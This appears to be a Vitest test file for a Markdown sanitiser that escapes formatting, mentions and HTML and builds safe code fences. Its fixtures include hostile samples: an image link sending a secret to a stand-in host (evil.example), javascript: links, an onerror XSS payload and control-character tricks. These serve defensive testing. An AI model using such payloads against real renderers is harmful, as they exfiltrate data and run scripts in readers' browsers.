import { describe, expect, it } from 'vitest';
import { fencedCodeBlock, sanitiseForMarkdown } from './index.js';

const at = String.fromCodePoint(0xff20);
const hash = String.fromCodePoint(0xff03);
const clean = (text: string) => sanitiseForMarkdown(text, 2000);

describe('sanitiseForMarkdown', () => {
  it.each([
    ['an exfiltrating image', '![x](https://evil.example/p.png?d=SECRET)', '\\[image removed\\]'],
    ['a javascript link', '[click me](javascript:alert(1))', 'click me'],
    ['a bare URL', 'see https://evil.example/x?d=1 now', 'see \\[link removed\\] now'],
    ['a www address', 'go to www.evil.example', 'go to \\[link removed\\]'],
    ['an autolink', '<https://evil.example>', '\\[link removed\\]'],
    ['raw HTML', '<img src=x onerror=alert(1)>', '&lt;img src=x onerror=alert\\(1\\)&gt;'],
    ['an @mention', 'ping @octocat and @org/team', `ping ${at}octocat and ${at}org/team`],
    ['an issue reference', 'fixes #12', `fixes ${hash}12`],
    [
      'Markdown formatting',
      '**bold** _it_ `code` | ~x~',
      '\\*\\*bold\\*\\* \\_it\\_ \\`code\\` \\| \\~x\\~',
    ],
  ])('neutralises %s', (_name, input, expected) => {
    expect(clean(input)).toBe(expected);
  });

  it('removes control and bidi characters and normalises line endings', () => {
    const esc = String.fromCharCode(0x1b);
    const rlo = String.fromCharCode(0x202e);
    expect(clean(`a${esc}[2J\r\nb${rlo}c`)).toBe('a\\[2J\nbc');
  });

  it('caps the length', () => {
    expect(sanitiseForMarkdown('x'.repeat(5000), 100)).toHaveLength(100);
  });

  it('keeps ordinary prose readable', () => {
    expect(clean('The name parameter reaches the query at line 20, so it is exploitable.')).toBe(
      'The name parameter reaches the query at line 20, so it is exploitable.',
    );
  });
});

describe('fencedCodeBlock', () => {
  it('uses a fence longer than any backtick run inside, so the content cannot close it', () => {
    const block = fencedCodeBlock('a\n```\n<script>\n````', 'diff');
    expect(block.startsWith('`````diff\n')).toBe(true);
    expect(block.endsWith('\n`````')).toBe(true);
  });

  it('reduces the info string to safe characters', () => {
    expect(fencedCodeBlock('x', 'diff onclick="x"').split('\n')[0]).toBe('```diffonclickx');
  });
});
